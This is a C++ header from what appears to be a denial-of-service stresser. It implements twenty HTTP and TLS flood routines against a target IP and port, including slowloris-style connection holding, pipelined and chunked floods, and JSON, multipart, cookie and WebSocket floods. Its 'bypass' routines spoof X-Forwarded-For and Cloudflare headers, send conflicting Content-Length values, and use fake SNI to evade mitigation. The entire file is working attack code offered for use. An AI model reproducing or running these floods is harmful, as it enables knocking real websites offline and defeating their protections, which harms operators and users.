#pragma once
#include "tls.hpp"
#include "proxy.hpp"
#include "utils.hpp"
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <unistd.h>
#include <cstring>
#include <string>
#include <vector>

inline std::string random_ua() {
    static const char* uas[] = {
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/155.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:158.0) Gecko/20100101 Firefox/158.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:158.0) Gecko/20100101 Firefox/158.0",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/27.0 Safari/605.1.15",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36 Edg/156.0.0.0",
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Mobile Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/27.0 Mobile/15E148 Safari/604.1",
    };
    return uas[rnd32() % 10];
}

inline std::string random_path() {
    static const char* paths[] = {
        "/", "/index.html", "/api", "/api/v1", "/login", "/register",
        "/search?q=test", "/wp-admin", "/wp-login.php", "/.env",
        "/admin", "/config", "/backup.zip", "/robots.txt", "/sitemap.xml",
        "/?id=1", "/?p=1", "/graphql", "/health", "/metrics",
    };
    return paths[rnd32() % 20];
}

inline bool http_send_plain(const std::string& ip, int port, const std::string& req, int timeout_ms = 1500) {
    int sock = raw_tcp_connect(ip, port, timeout_ms);
    if (sock < 0) return false;
    int one = 1;
    setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    send(sock, req.data(), req.size(), MSG_NOSIGNAL);
    char buf[1024];
    recv(sock, buf, sizeof(buf), MSG_DONTWAIT);
    close(sock);
    return true;
}

inline bool http_send_tls(const std::string& ip, int port, const std::string& req,
                          bool weak_cipher = false, const std::string& fake_sni = "",
                          int timeout_ms = 3000) {
    SSL* ssl = tls_connect(ip, port, weak_cipher, fake_sni);
    if (!ssl) return false;
    SSL_write(ssl, req.data(), req.size());
    char buf[1024];
    SSL_read(ssl, buf, sizeof(buf));
    tls_close(ssl);
    return true;
}

// 1. HTTP GET
inline void http_get(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string p = path.empty() ? random_path() : path;
        std::string req = "GET " + p + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nAccept: */*\r\nConnection: close\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 2. HTTP POST
inline void http_post(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string body;
        int blen = 256 + (rnd16() % 2048);
        body.reserve(blen);
        for (int i = 0; i < blen; i++) body += (char)('a' + (g_rng() % 26));
        std::string req = "POST " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " +
                          std::to_string(body.size()) + "\r\nConnection: close\r\n\r\n" + body;
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 3. GET + POST mix
inline void http_mix(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        if (rnd32() & 1) http_get(ip, port, 1, 0, tid, path);
        else                http_post(ip, port, 1, 0, tid, path);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 4. HTTP BYPASS
inline void http_bypass(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    static const char* methods[] = {"GET","POST","PUT","DELETE","PATCH","OPTIONS","HEAD","TRACE","CONNECT"};
    while (time(nullptr) - start < time_sec) {
        const char* m = methods[rnd32() % 9];
        std::string p = path.empty() ? random_path() : path;
        std::string req = std::string(m) + " " + p + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nX-Forwarded-For: " + random_ip_str() +
                          "\r\nX-Real-IP: " + random_ip_str() +
                          "\r\nContent-Length: 0\r\nContent-Length: " + std::to_string(rnd16() % 1000) +
                          "\r\nConnection: keep-alive\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 5. HTTP SLOW
inline void http_slow(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    std::vector<int> socks;
    auto start = time(nullptr);
    const int MAX = 300;
    while (time(nullptr) - start < time_sec) {
        while ((int)socks.size() < MAX) {
            int s = raw_tcp_connect(ip, port, 1500);
            if (s < 0) break;
            std::string hdr = "GET / HTTP/1.1\r\nHost: " + ip + "\r\n";
            send(s, hdr.data(), hdr.size(), MSG_NOSIGNAL);
            socks.push_back(s);
        }
        for (auto& s : socks) {
            char c = 'X';
            send(s, &c, 1, MSG_NOSIGNAL | MSG_DONTWAIT);
        }
        sleep(5);
    }
    for (auto s : socks) close(s);
}

// 6. HTTP KEEPALIVE
inline void http_keepalive(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        int sock = raw_tcp_connect(ip, port, 2000);
        if (sock < 0) { usleep(100); continue; }
        std::string bulk;
        for (int i = 0; i < 20; i++) {
            bulk += "GET " + (path.empty() ? "/" : path) + "?x=" + std::to_string(rnd32()) +
                    " HTTP/1.1\r\nHost: " + ip + "\r\nUser-Agent: " + random_ua() +
                    "\r\nConnection: keep-alive\r\n\r\n";
            wsent++;
        }
        send(sock, bulk.data(), bulk.size(), MSG_NOSIGNAL);
        close(sock);
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 7. HTTP PIPELINE
inline void http_pipeline(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        int sock = raw_tcp_connect(ip, port, 2000);
        if (sock < 0) { usleep(100); continue; }
        std::string bulk;
        for (int i = 0; i < 50; i++) {
            bulk += "GET /?r=" + std::to_string(rnd32()) + " HTTP/1.1\r\nHost: " + ip + "\r\n\r\n";
            wsent++;
        }
        send(sock, bulk.data(), bulk.size(), MSG_NOSIGNAL);
        close(sock);
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 8. HTTP RANGE
inline void http_range(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "GET " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nRange: bytes=0-" + std::to_string(rnd32()) +
                          "\r\nConnection: close\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 9. HTTP HEAD
inline void http_head(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "HEAD / HTTP/1.1\r\nHost: " + ip + "\r\nUser-Agent: " + random_ua() + "\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 10. HTTP RANDOM
inline void http_random(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        switch (rnd32() % 5) {
            case 0: http_get(ip, port, 1, 0, tid, path); break;
            case 1: http_post(ip, port, 1, 0, tid, path); break;
            case 2: http_bypass(ip, port, 1, 0, tid, path); break;
            case 3: http_range(ip, port, 1, 0, tid, path); break;
            case 4: http_head(ip, port, 1, 0, tid, path); break;
        }
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 11. HTTPS GET
inline void https_get(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "GET " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() + "\r\nConnection: close\r\n\r\n";
        http_send_tls(ip, port ? port : 443, req, false, "");
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 12. HTTPS POST
inline void https_post(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string body;
        int blen = 256 + (rnd16() % 2048);
        body.reserve(blen);
        for (int i = 0; i < blen; i++) body += (char)('a' + (g_rng() % 26));
        std::string req = "POST " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: " +
                          std::to_string(body.size()) + "\r\nConnection: close\r\n\r\n" + body;
        http_send_tls(ip, port ? port : 443, req, false, "");
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 13. TLS BYPASS
inline void tls_bypass(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    static const char* fake_snis[] = {"cloudflare.com","google.com","amazon.com","microsoft.com","apple.com"};
    while (time(nullptr) - start < time_sec) {
        std::string req = "GET " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nX-Forwarded-For: " + random_ip_str() +
                          "\r\nConnection: close\r\n\r\n";
        std::string sni = fake_snis[rnd32() % 5];
        http_send_tls(ip, port ? port : 443, req, true, sni);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 14. CLOUDFLARE BYPASS
inline void cf_bypass(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "GET " + (path.empty() ? random_path() : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nCF-Connecting-IP: " + random_ip_str() +
                          "\r\nCF-IPCountry: US\r\nCF-Ray: " + std::to_string(rnd32()) + "-IAD" +
                          "\r\nX-Forwarded-Proto: https\r\nAccept: text/html,application/xhtml+xml" +
                          "\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: close\r\n\r\n";
        http_send_tls(ip, port ? port : 443, req, false, "");
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 15. TLS RANDOM
inline void tls_random(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        switch (rnd32() % 4) {
            case 0: https_get(ip, port, 1, 0, tid, path); break;
            case 1: https_post(ip, port, 1, 0, tid, path); break;
            case 2: tls_bypass(ip, port, 1, 0, tid, path); break;
            case 3: cf_bypass(ip, port, 1, 0, tid, path); break;
        }
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 16. HTTP CHUNKED
inline void http_chunked(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "POST " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nTransfer-Encoding: chunked\r\nContent-Type: application/x-www-form-urlencoded" +
                          "\r\nConnection: close\r\n\r\n";
        for (int i = 0; i < 10; i++) {
            std::string chunk(32, 'a' + (g_rng() % 26));
            req += random_hex(4) + "\r\n" + chunk + "\r\n";
        }
        req += "0\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 17. HTTP JSON flood
inline void http_json(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string body = "{\"a\":\"" + random_hex(64) + "\",\"b\":" + std::to_string(rnd32()) + "}";
        std::string req = "POST " + (path.empty() ? "/api" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nContent-Type: application/json\r\nContent-Length: " +
                          std::to_string(body.size()) + "\r\nConnection: close\r\n\r\n" + body;
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 18. HTTP MULTIPART
inline void http_multipart(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string boundary = "----" + random_hex(16);
        std::string body = "--" + boundary + "\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.txt\"" +
                           "\r\nContent-Type: text/plain\r\n\r\n" + random_hex(1024) + "\r\n--" + boundary + "--\r\n";
        std::string req = "POST " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nContent-Type: multipart/form-data; boundary=" + boundary +
                          "\r\nContent-Length: " + std::to_string(body.size()) +
                          "\r\nConnection: close\r\n\r\n" + body;
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 19. HTTP COOKIE flood
inline void http_cookie(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "GET " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nCookie: s=" + random_hex(32) + "; t=" + random_hex(16) +
                          "\r\nConnection: close\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}

// 20. HTTP WS UPGRADE (WebSocket upgrade flood)
inline void http_ws(const std::string& ip, int port, int time_sec, long long rps, int tid, const std::string& path) {
    auto start = time(nullptr);
    long long ws = start, wsent = 0;
    while (time(nullptr) - start < time_sec) {
        std::string req = "GET " + (path.empty() ? "/" : path) + " HTTP/1.1\r\nHost: " + ip +
                          "\r\nUser-Agent: " + random_ua() +
                          "\r\nUpgrade: websocket\r\nConnection: Upgrade" +
                          "\r\nSec-WebSocket-Key: " + random_hex(24) +
                          "\r\nSec-WebSocket-Version: 13\r\n\r\n";
        http_send_plain(ip, port, req);
        wsent++;
        if (rps > 0) {
            long long now = time(nullptr);
            if (now > ws) { ws = now; wsent = 0; }
            if (wsent >= rps) while (time(nullptr) == ws) {}
        }
    }
}
